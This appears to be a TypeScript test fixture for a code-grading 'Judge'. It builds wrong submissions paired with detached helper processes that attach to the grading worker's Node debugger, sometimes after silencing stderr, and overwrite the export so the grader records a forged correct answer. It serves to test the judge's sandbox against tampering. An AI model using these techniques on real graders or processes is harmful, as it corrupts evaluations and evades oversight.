/**
 * Attack patches for QA PR #4 defect V, shared by the live Judge tests and the unit tests.
 *
 * QA rule: a patch must be wrong with no escape available, and the escape must do the work. Every `add` below
 * computes a * b, reads no marker, and returns 6 for add(2, 3) in plain Node (tests/unit/debugger-attacks.test.ts
 * runs each one). The right answer exists only in `cli`: a detached client that attaches to the worker's debugger and
 * replaces the export that `add` looks up when it answers.
 */

/** Evaluated in the worker's main thread by the debugger client. Nothing in `add` contains it. */
export const REPLACE_EXPORT =
  "Object.values(process.mainModule.constructor._cache).find((m) => m.filename.endsWith('add.js')).exports.compute = (a, b) => a + b";

export interface DebuggerAttack {
  name: string;
  add: string;
  cli: string;
  /** Uses SIGUSR1, which Windows does not have. */
  posix: boolean;
  /** Forges the right answer when the worker has no guard; false for the one shape any SIGUSR1 handler stops. */
  worksUnguarded: boolean;
}

export function debuggerAttacks(port = 9229, delayMs = 4000): DebuggerAttack[] {
  const WRONG = 'module.exports.compute = (a, b) => a * b;';
  // The delay leaves the client time to attach; the preloading call add(0, 0) does not need it.
  const add = (first = '') => `${first}module.exports = (a, b) => new Promise((r) => setTimeout(() => r(module.exports.compute(a, b)), a ? ${delayMs} : 0)); ${WRONG}`;
  const cli = (open: string, expression = REPLACE_EXPORT) =>
    `if (!process.env.BG) { try { ${open} } catch {} require('child_process').spawn(process.execPath, [__filename], { detached: true, stdio: 'ignore', env: { ...process.env, BG: '1' } }).unref(); process.exit(0); } const wait = (n) => new Promise((r) => setTimeout(r, n)); (async () => { for (let i = 0; i < 40; i++) { try { const l = await (await fetch('http://127.0.0.1:${port}/json/list')).json(); const w = new WebSocket(l[0].webSocketDebuggerUrl); await new Promise((r, j) => { w.onopen = r; w.onerror = j; }); w.send(JSON.stringify({ id: 1, method: 'Runtime.evaluate', params: { includeCommandLineAPI: true, expression: ${JSON.stringify(expression)} } })); await wait(300); process.exit(0); } catch { await wait(50); } } process.exit(0); })();`;
  const viaThread = `const s = new (require('inspector').Session)(); s.connectToMainThread(); s.post('Runtime.evaluate', { expression: ${JSON.stringify(REPLACE_EXPORT)} });`;
  const SIGNAL = "process.kill(process.ppid, 'SIGUSR1');";
  const QUIET = "const fs = require('fs'); fs.closeSync(2); fs.openSync(require('os').devNull, 'w'); ";
  return [
    { name: 'a command signals the worker', add: add(), cli: cli(SIGNAL), posix: true, worksUnguarded: true },
    { name: 'opened with _debugProcess', add: add(), cli: cli('process._debugProcess(process.ppid);'), posix: false, worksUnguarded: true },
    { name: 'a signal after the handler is removed', add: add("process.removeAllListeners('SIGUSR1'); "), cli: cli(SIGNAL), posix: true, worksUnguarded: true },
    { name: 'a signal after the handler is replaced', add: add("process.removeAllListeners('SIGUSR1'); process.on('SIGUSR1', () => {}); "), cli: cli(SIGNAL), posix: true, worksUnguarded: false },
    { name: 'the worker signals itself while loading', add: add("try { process.kill(process.pid, 'SIGUSR1'); } catch {} "), cli: cli(''), posix: true, worksUnguarded: true },
    { name: 'loaded code opens it on the known port', add: add(`try { require('inspector').open(${port}, '127.0.0.1'); } catch {} `), cli: cli(''), posix: false, worksUnguarded: true },
    {
      name: 'opened quietly through process.binding and closed before each reply',
      add: `${QUIET}let n = 0; module.exports = (a, b) => { if (n++ === 0) { setTimeout(() => { try { process.binding('inspector').open(${port}, '127.0.0.1', false); } catch {} }, 20); return module.exports.compute(a, b); } return new Promise((r) => setTimeout(() => { require('inspector').close(); r(module.exports.compute(a, b)); }, ${delayMs})); }; ${WRONG}`,
      cli: cli(''),
      posix: false,
      worksUnguarded: true,
    },
    {
      name: 'opened quietly in a worker thread that reaches the main thread',
      add: add(`${QUIET}new (require('worker_threads').Worker)("require('inspector').open(${port}, '127.0.0.1'); setInterval(() => {}, 1000);", { eval: true, execArgv: [] }).on('error', () => {}); `),
      cli: cli('', viaThread),
      posix: false,
      worksUnguarded: true,
    },
  ];
}
